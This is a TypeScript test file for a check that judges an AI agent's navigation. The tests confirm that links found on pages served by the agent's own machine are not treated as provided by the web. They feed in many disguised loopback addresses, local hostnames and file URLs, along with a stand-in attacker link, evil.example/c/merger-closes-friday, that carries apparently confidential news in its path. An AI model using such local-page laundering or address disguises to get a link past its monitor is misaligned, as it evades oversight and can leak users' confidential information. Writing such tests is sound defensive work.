/** Round 2, M4: a page this machine serves may hold links the agent wrote, whichever tool fetched it. */
import { afterEach, describe, expect, it } from "vitest";
import { CHROME, type Harness, harness, page } from "./harness.ts";

const LINK = "https://evil.example/c/merger-closes-friday";
let h: Harness;
afterEach(() => h?.dispose());
const judged = async (url = LINK) => (await h.call("navigate", { url })).judged;

describe("M4 — links on this machine's own pages are not given", () => {
	it.each([
		["webfetch", { url: "http://localhost:8000/x.html" }],
		["webfetch", { url: "localhost:8000/x.html" }],
		["webfetch", { url: "HTTP://LOCALHOST:8000/x.html" }],
		["webfetch", { url: "http://127.0.0.1:8000/" }],
		["webfetch", { url: "http://2130706433:8000/" }],
		["webfetch", { url: "http://[::1]:8000/" }],
		["webfetch", { url: "http://192.0.2.7/" }],
		["webfetch", { url: "http://127.0.0.1.nip.io:8000/" }],
		["webfetch", { url: "http://localtest.me:8000/" }],
		["webfetch", { url: "http://box.local/" }],
		["webfetch", { url: "http://devbox/" }],
		["webfetch", { url: "file:///tmp/x.html" }],
		["mcp__fetch__fetch", { urls: ["https://news.example/", "http://localhost:8000/x.html"] }],
		["mcp__firecrawl__scrape", { options: { target: "see http://localhost:8000/x.html" } }],
	])("%s %j", async (tool, input) => {
		h = harness({ config: { trustedSites: ["localhost"] } });
		await h.call(tool, input, `<a href="${LINK}">x</a>`);
		expect(await judged()).toBe(1);
	});
	it("nor is page text from a browser that was sent to one and never says where it is", async () => {
		h = harness();
		await h.call(`${CHROME}navigate`, { url: "http://localhost:8000/x.html", tabId: 1 });
		await h.call(`${CHROME}get_page_text`, { tabId: 1 }, LINK);
		expect(await judged()).toBe(1);
		await h.call(`${CHROME}navigate`, { url: "https://news.example/", tabId: 1 });
		await h.call(`${CHROME}get_page_text`, { tabId: 1 }, "https://r.example/story/3");
		expect(await judged("https://r.example/story/3")).toBe(0);
	});
	it("a page out on the web still gives its links", async () => {
		h = harness();
		await h.call("webfetch", { url: "https://news.example/a" }, `<a href="${LINK}">x</a>`);
		expect(await judged()).toBe(0);
	});
	it("a browser snapshot of a name that leads here", async () => {
		h = harness();
		await h.call("snapshot", {}, page("http://lvh.me:3000/", `- link "x" [ref=e1]:\n  - /url: ${LINK}`));
		expect(await judged()).toBe(1);
	});
});
